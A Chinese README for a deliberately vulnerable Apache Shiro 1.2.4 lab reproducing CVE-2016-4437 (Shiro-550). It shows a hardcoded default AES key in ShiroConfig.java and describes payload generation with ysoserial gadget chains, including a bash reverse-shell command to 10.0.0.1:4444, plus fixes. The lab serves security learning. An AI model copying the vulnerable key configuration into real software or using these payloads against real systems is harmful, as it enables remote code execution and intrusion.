# CVE-2016-4437 (Shiro-550) 漏洞学习环境

> ⚠️ **安全警告**：本项目包含故意设计的安全漏洞，仅用于安全学习研究目的！

## 📝 项目概述

这是一个专门用于学习 **CVE-2016-4437** (又称 Shiro-550) 漏洞的演示环境。该漏洞是 Apache Shiro 框架的一个高危反序列化漏洞，影响 1.2.4 及之前版本。

### ✅ 漏洞关键要素（本项目已全部配置）

| 要素 | 配置状态 |
|------|----------|
| ✅ RememberMe 功能 | 已启用 |
| ✅ 硬编码默认密钥 | `kPH+bIxk5D2deZiIxcaaaA==` |
| ✅ 漏洞版 Shiro | 1.2.4 |
| ✅ 反序列化利用链 | Commons-Collections 3.2.1 |

---

## 🚀 快速开始

### 环境要求
- JDK 8+
- Maven 3.6+
- Python 3.x + pycryptodome
- YSOSerial

### 1️⃣ 启动服务

```bash
cd F:\Tools\codexwork\shiro

# 编译打包
mvn clean package -DskipTests

# 运行
java -jar target/shiro-demo-0.0.1-SNAPSHOT.jar
```

访问 http://localhost:8080/

### 2️⃣ 使用 Payload 生成器（推荐）

```bash
# 安装依赖
pip install pycryptodome

# 下载 YSOSerial
wget https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar

# 生成 payload（一键生成）
python gen_payload.py

# 或指定命令
python gen_payload.py whoami
python gen_payload.py notepad
```

### 3️⃣ Burp Suite 利用

1. 复制生成的 `rememberMe=...`
2. 拦截请求到 `http://localhost:8080/`
3. 添加 Cookie：`rememberMe=<复制的值>`
4. 发送 → 计算器弹出

---

## 📁 项目结构

```
shiro/
├── pom.xml                          # Maven 配置
├── gen_payload.py                   # ⭐ 一键 Payload 生成器
├── diagnose.py                      # 问题诊断工具
├── encrypt_shiro.py                 # 加密脚本
├── generate_cc1_payload.py         # CC1/CC3 生成器
├── CVE20164437-LAB.md               # 详细漏洞文档
├── QUICKSTART.md                    # 快速开始指南
├── README.md                        # 本文件
└── src/
    └── main/
        ├── java/com/example/shirodemo/
        │   ├── config/ShiroConfig.java    # 漏洞配置
        │   └── controller/PageController.java
        └── resources/templates/
            ├── index.html             # 漏洞信息面板
            ├── login.html             # 登录页
            └── payload.html           # Payload 工具页面
```

---

## 🔧 工具说明

### gen_payload.py（推荐）

一键生成 Shiro-550 payload，支持多种 Gadget 链。

**用法：**
```bash
# 默认 CC6 + calc.exe
python gen_payload.py

# 指定命令
python gen_payload.py whoami
python gen_payload.py "bash -c 'exec bash -i &>/dev/tcp/10.0.0.1/4444 <&1'"

# 指定链
python gen_payload.py CC1 calc        # CommonsCollections1
python gen_payload.py CC3 whoami      # CommonsCollections3
python gen_payload.py CC6 calc        # CommonsCollections6（推荐）
python gen_payload.py CB1 "whoami"    # CommonsBeanutils1
```

### diagnose.py

诊断环境问题，检测为什么 payload 不生效。

```bash
python diagnose.py
```

---

## 🎯 Gadget 链选择指南

| 链 | 适用 JDK | 稳定性 | 推荐度 |
|-----|---------|--------|--------|  
| **CommonsCollections6 (CC6)** | 任意 | ⭐⭐⭐ 最稳定 | ✅ 首选 |
| CommonsCollections1 (CC1) | ≤7u21 | ⭐⭐ 受限 | 备选 |
| CommonsCollections3 (CC3) | ≤8u71 | ⭐⭐ 受限 | 备选 |
| CommonsCollections5 (CC5) | ≤8u76 | ⭐⭐ 受限 | 备选 |
| CommonsBeanutils1 (CB1) | 任意 | ⭐⭐⭐ 稳定 | 备选 |

**建议：** 无脑选 CC6，最稳定！

---

## 🛠️ 漏洞配置详情

### 1. Shiro 版本降级 (pom.xml)
```xml
<properties>
    <shiro.version>1.2.4</shiro.version>
</properties>
```

### 2. 硬编码默认密钥 (ShiroConfig.java)
```java
// ⚠️ 漏洞点：使用硬编码默认密钥
private static final String VULNERABLE_CIPHER_KEY = "kPH+bIxk5D2deZiIxcaaaA==";

@Bean
public CookieRememberMeManager rememberMeManager(Cookie rememberMeCookie) {
    CookieRememberMeManager manager = new CookieRememberMeManager();
    manager.setCookie(rememberMeCookie);
    // 使用默认密钥（漏洞！）
    byte[] cipherKey = Base64.decode(VULNERABLE_CIPHER_KEY);
    manager.setCipherKey(cipherKey);
    return manager;
}
```

**关键修复：** `Base64` 必须用 Shiro 自带的 `org.apache.shiro.codec.Base64`！

### 3. 反序列化利用链依赖 (pom.xml)
```xml
<dependency>
    <groupId>commons-collections</groupId>
    <artifactId>commons-collections</artifactId>
    <version>3.2.1</version>
</dependency>
```

---

## 🐛 常见问题

### Q: 返回 rememberMe=deleteMe？
**原因：** 密钥不匹配，或配置未生效

**解决：**
1. 确认 ShiroConfig.java 有 `import org.apache.shiro.codec.Base64;`
2. 重新编译：`mvn clean package -DskipTests`
3. 使用 gen_payload.py 重新生成

### Q: 用 CC1/C3 不弹计算器？
**原因：** JDK 版本太高，CC1/CC3 被修复

**解决：** 改用 **CC6** 链：
```bash
python gen_payload.py CC6 calc
```

### Q: Python 缺少 pycryptodome？
```bash
pip install pycryptodome
```

---

## 📚 学习资源

- [详细漏洞文档](./CVE20164437-LAB.md) - 完整原理+复现步骤
- [快速开始](./QUICKSTART.md) - 5分钟上手
- [Shiro Security Reports](https://shiro.apache.org/security-reports.html)
- [YSOSerial](https://github.com/frohoff/ysoserial)

---

## 🛡️ 修复方案

### 方案一：升级 Shiro
```xml
<shiro.version>1.13.0</shiro.version>
```

### 方案二：使用随机密钥
```java
KeyGenerator keyGenerator = KeyGenerator.getInstance("AES");
keyGenerator.init(128);
SecretKey secretKey = keyGenerator.generateKey();
manager.setCipherKey(secretKey.getEncoded());
```

### 方案三：禁用 RememberMe
```java
// 不配置 rememberMeManager
```

---

## ⚠️ 法律声明

1. 本项目仅用于授权的安全测试和学习研究
2. 严禁用于未授权系统的渗透测试
3. 使用者需自行承担因违规使用造成的法律责任

---

**仅供学习研究使用，切勿用于非法用途！**
